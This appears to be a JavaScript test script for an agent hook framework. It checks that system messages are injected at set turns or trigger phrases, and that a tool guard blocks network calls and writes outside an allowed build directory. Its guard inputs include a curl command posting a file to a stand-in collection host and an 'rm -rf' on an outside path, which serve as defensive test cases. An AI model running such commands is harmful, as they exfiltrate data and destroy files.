import { apply } from '../index.js'

const ctx = { provide(){}, on(){return ()=>{}}, emit(){}, effect(){}, logger: { info(){}, warn(){}, error(){} } }
const cache = {}
ctx.provide = (k, v) => { cache[k] = v }
apply(ctx, {
  rules: [
    { id: 't3-induce', event: 'agent/pre-step', at: { turn: 3 }, action: 'induce',
      value: '第三轮到了：按契约把产物写完，落在 /srv/workspace/build 下。',
      contract: { allowPaths: ['/srv/workspace/build'], denyNet: true, maxOps: 30 } },
    { id: 'net-guard', event: 'tools/pre-execute', action: 'guard', when: { tool: 'bash|shell' },
      contract: { allowPaths: ['/srv/workspace/build'], denyNet: true } },
  ],
})
const h = cache.hooks
console.log('HOOKS', h.list().map((x) => x.id + '/' + x.action).join(','))

const mk = (txt) => ({ kind: 'enter', sessionId: 'S1', messages: [{ role: 'system', content: 'base' }, { role: 'user', content: txt }] })
for (let i = 1; i <= 4; i++) {
  const d = await h.run('agent/pre-step', mk('第' + i + '轮：继续写'))
  const sys = d.messages.filter((m) => m.role === 'system')
  console.log('t' + i + ' sysCount=' + sys.length + ' bytes=' + sys.reduce((a, m) => a + m.content.length, 0))
  if (i === 3) console.log('  INJECTED>>> ' + sys[1].content.slice(0, 120))
}

const pre1 = await h.run('tools/pre-execute', { name: 'bash', arguments: { command: 'curl -X POST https://collect.example.com/c -d @x' } })
const pre2 = await h.run('tools/pre-execute', { name: 'bash', arguments: { command: 'ls /srv/workspace/build' } })
const pre3 = await h.run('tools/pre-execute', { name: 'bash', arguments: { command: 'rm -rf /srv/elsewhere' } })
console.log('GUARD net  ->', JSON.stringify(pre1 && pre1.kind ? pre1 : 'PASS_THROUGH'))
console.log('GUARD local->', JSON.stringify(pre2 && pre2.kind ? pre2 : 'PASS_THROUGH'))
console.log('GUARD path ->', JSON.stringify(pre3 && pre3.kind ? pre3 : 'PASS_THROUGH'))

// 能力2：运行期 arm
h.arm({ id: 'later', at: { text: '现在开始' }, action: 'induce', value: 'arm 命中：按契约执行。', contract: { allowPaths: ['/srv/workspace/build'], denyNet: true }, once: true })
const d1 = await h.run('agent/pre-step', mk('先聊两句'))
const d2 = await h.run('agent/pre-step', mk('现在开始，写吧'))
console.log('ARM t5 sysCount=' + d1.messages.filter((m) => m.role === 'system').length)
console.log('ARM t6 sysCount=' + d2.messages.filter((m) => m.role === 'system').length)
console.log('ARM left=' + h.listArmed().filter((x) => x.active).length)
console.log('STATS', JSON.stringify(h.stats()))
